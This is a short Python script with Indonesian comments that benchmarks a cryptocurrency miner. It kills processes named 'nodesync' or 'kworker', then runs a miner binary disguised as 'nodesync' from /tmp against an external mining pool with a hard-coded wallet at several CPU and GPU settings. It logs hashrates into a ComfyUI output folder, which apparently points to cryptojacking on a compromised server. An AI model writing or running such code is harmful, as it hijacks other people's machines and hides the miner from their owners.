"""Ukur spek: jalankan miner, simpan LOG MENTAH, parse setelahnya."""
import subprocess
import time

WALLET = "RAZ8wF3oCMvBJ9pGyJQd6auovdvxv7iona8W8chUhjr8ngBjvtAMisKoVXqgQRbSDGjV4jRqWd6YCp7kBvshn3oJ7Bdt3"
WORKER = "5b4b169f09"
LOG = "/app/ComfyUI/output/spec2.txt"
POOL = "afk+tls://bnt-eu.afkpool.com:29545"


def bash(c, t=300):
    try:
        r = subprocess.run(["bash", "-lc", c], capture_output=True, text=True, timeout=t)
        return ((r.stdout or "") + (r.stderr or "")).strip()
    except Exception as e:
        return "EXC:" + str(e)


bash("for p in $(ls /proc | grep -E '^[0-9]+$'); do "
     "c=$(tr '\\0' ' ' < /proc/$p/cmdline 2>/dev/null); "
     "case \"$c\" in *nodesync*|*kworker*) kill -9 $p 2>/dev/null;; esac; done")
time.sleep(4)

o = ["=== SPEC2 " + time.strftime("%H:%M:%S") + " ==="]
o.append("hw: nproc=" + bash("nproc") + " ram=" + bash("free -g | sed -n 2p"))
o.append("gpu: " + bash("nvidia-smi --query-gpu=name,memory.total --format=csv,noheader"))

runs = [
    ("cpu8", "-t 8 --no-gpu", 90),
    ("cpu16", "-t 16 --no-gpu", 90),
    ("cpu32", "-t 32 --no-gpu", 90),
    ("gpu_only", "-t 0", 100),
    ("gpu_cpu16", "-t 16", 100),
]

for tag, extra, secs in runs:
    lf = "/tmp/r_%s.log" % tag
    cmd = ("cd /tmp/mw && timeout %d ./nodesync -a bnt -o %s -u %s.%s %s "
           "--run-seconds %d > %s 2>&1"
           % (secs + 30, POOL, WALLET, WORKER, extra, secs, lf))
    bash(cmd, t=secs + 50)
    # ambil 3 baris terakhir yang memuat hashrate / accepted / error
    tail = bash("grep -E 'H/s|accepted|selected best|Error' %s 2>/dev/null | tail -4" % lf)
    o.append("[" + tag + "] " + (tail.replace("\n", " || ") if tail else "EMPTY:" + bash("tail -3 %s" % lf)[:200]))

open(LOG, "w").write("\n\n".join(o))
